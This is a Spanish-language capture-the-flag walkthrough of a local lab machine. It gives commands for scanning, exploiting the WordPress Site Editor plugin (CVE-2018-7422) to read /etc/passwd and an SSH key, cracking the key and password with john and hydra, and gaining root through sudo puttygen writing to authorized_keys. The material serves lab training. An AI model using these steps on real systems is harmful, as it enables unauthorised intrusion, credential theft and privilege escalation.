<img width="456" alt="image" src="https://github.com/user-attachments/assets/fdb252d4-56db-4b57-8ff1-a8bf250450fc">

Primero realizaremos el nmap para descubrir puertos y versiones disponibles, **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 172.17.0.2**

<img width="341" alt="image" src="https://github.com/user-attachments/assets/4700c41b-8492-4d61-b68a-ecc28e297465">

donde descubrimos un wordpress, así que aprovecharemos y realizaremos un escaneo de vulnerabilidades de plugin y de usuarios,usando la herramienta 
wpscan, **wpscan --url 172.17.0.2  --enumerate vp,u**

<img width="375" alt="image" src="https://github.com/user-attachments/assets/bc267ea2-2baf-496a-8874-68eb87f3ab1f">

tras analizar la información no encontramos nada, así que nos ponemos manos a la obra con leer el código fuente y a ver que vemos,

<img width="644" alt="image" src="https://github.com/user-attachments/assets/dacae265-e9cd-4fee-8dea-5a4563691900">


encontramos un "plugin site editor version 1.0" 

<img width="667" alt="image" src="https://github.com/user-attachments/assets/89731ae6-1520-4ced-926e-cc563bc6df6b">

Ahora buscamos este plugin en google y encontramos el siguiente exploit.

<img width="382" alt="image" src="https://github.com/user-attachments/assets/b21bdba8-7836-4ffd-b53d-c83a79c21323">

Así que probamos este exploit usandolo de la siguiente manera.
1.- añadiremos la ip de la máquina victima a nuestro archivo /etc/host con el nombre que aparece en la lectura del código 

<img width="61" alt="image" src="https://github.com/user-attachments/assets/0fbe7526-a134-415d-8ddf-82253aec50ff">

2.- descargamos el github con el siguiente comando, desde nuestra shell usamos **git clone https://github.com/jessisec/CVE-2018-7422.git**

<img width="299" alt="image" src="https://github.com/user-attachments/assets/b8fbc1f8-62b1-49bb-b260-d75df00d641d">

3.- accedemos a la ruta del archivo

<img width="154" alt="image" src="https://github.com/user-attachments/assets/04adce29-c329-4cae-bc4e-68fd1af0f81c">

y luego usamos el exploit que lo contiene de la siguiente manera **python3 CVE-2018-7422.py -u <url> -i**

obteniendo como resultado, el archivo **/etc/passwd**

<img width="238" alt="image" src="https://github.com/user-attachments/assets/79b40134-5a26-4aff-9566-442ff137996f">

donde analizando este archivo encontramos un usuario "curiosito"

<img width="335" alt="image" src="https://github.com/user-attachments/assets/1feb13be-366f-4f17-8f83-9179bba07609">


Donde aprovechando la vulnerabilidad, ejecutaré el comando para encontrar alguna id_rsa así de esta forma podemos abusar de ssh para poder acceder

<img width="296" alt="image" src="https://github.com/user-attachments/assets/70243904-f012-4e3a-98a9-a8f598bbf799">

guardamos la ir_rsa en un archivo que creemos en nuestro equipo, en mi caso se llama **id-rsa**

<img width="86" alt="image" src="https://github.com/user-attachments/assets/3040d00a-5733-4d59-9ea0-d97813327417">

posteriormente he usado la herramienta ssh2john de la siguiente forma **ssh2john id-rsa > hash** porque las id_rsa viene encriptada y hay que sacar la pass

<img width="119" alt="image" src="https://github.com/user-attachments/assets/58624225-d754-41c4-9b67-36a886a5c2f1">


y por último he realizado fuerza bruta sobre este hash, usando el diccionario rockyou, obteniendo el siguiente resultado

<img width="383" alt="image" src="https://github.com/user-attachments/assets/2e5a346f-42b2-4308-ae5c-400b6de078f1">

Ahora antes de acceder por ssh debemos darle permisos 600 a este id-rsa, que lo haremos de la siguiente manera **chmod 600 id-rsa**

<img width="102" alt="image" src="https://github.com/user-attachments/assets/79e686b1-9654-461e-989b-e11a75eb8aac">

Una vez dado, ya podremos acceder por ssh pero debemos usar el archivo id-rsa, así que, usaremos el siguiente comando
**ssh curiosito@172.17.0.2 -i id-rsa** posteriormente pondremos nos solicitará la clave que hemos descifrado y ya estaremos dentro.

<img width="398" alt="image" src="https://github.com/user-attachments/assets/8b8ff835-e9ce-46d2-bd8b-ee10d2c82e3f">

Ahora toca escalar privilegios, tras revisar la máquina no veo ninguna información interesante, así que aprovecho y hago un ataque de fuerza bruta a este usuario **hydra -l curiosito -P /usr/share/wordlists/rockyou.txt** obteniendo la siguiente información.

<img width="383" alt="image" src="https://github.com/user-attachments/assets/2fcec7fd-29ac-4b61-88fd-d4caceeb3661">

Ahora aprovecharé para hacer un sudo -l 

<img width="474" alt="image" src="https://github.com/user-attachments/assets/141b3994-7f98-4cfa-a49e-8861dbe3e2bf">

Como observamos el binario Puttygen es el vulnerable, lo que conlleva a crear unas claves rsa para poder explotarlo, así que seguiremos estos pasos.
1.- **puttygen -t rsa -b 2048 -O private-openssh -o ~/.ssh/clave_root** con este comando estoy creando una clave rsa de 2048 bits que es privada y que será guardada en "/home/curiosito/.ssh/" y además el archivo se llamará "clave_root"

(Le daremos a Enter hasta obtener nuevamente el promp)

<img width="379" alt="image" src="https://github.com/user-attachments/assets/1ee66f24-6141-4c07-bbe7-641a149b9264">

Posteriormente al paso anterior, copiaremos el archivo rsa a la carpeta "/root/.ssh/clave_root" para ello usarmos el siguiente comando.
2.- **sudo puttygen /home/curiosito/.ssh/clave_root -o /root/.ssh/clave_root**

<img width="407" alt="image" src="https://github.com/user-attachments/assets/0af37bf1-94f2-48fe-aeda-0efc778f6fe6">

y por último la añadiremos a claves autorizadas, para que sea reconocida a la hora de escalar privilegios como clave del usuario root.

3.-**sudo puttygen /home/curiosito/.ssh/clave_root -o /root/.ssh/authorized_keys -O public-openssh**

<img width="473" alt="image" src="https://github.com/user-attachments/assets/0c8682b2-078b-409f-a0ef-ebc68185b17f">

Ahora vamos a conectarnos desde la misma máquina pero esta vez como usuario root para ello usaremos el comando.
**ssh root@localhost -i /home/curiosito/.ssh/clave_root** y ya seremos root.

<img width="398" alt="image" src="https://github.com/user-attachments/assets/2714d28b-c0ce-4525-8ca2-9d6f3e467f84">




 













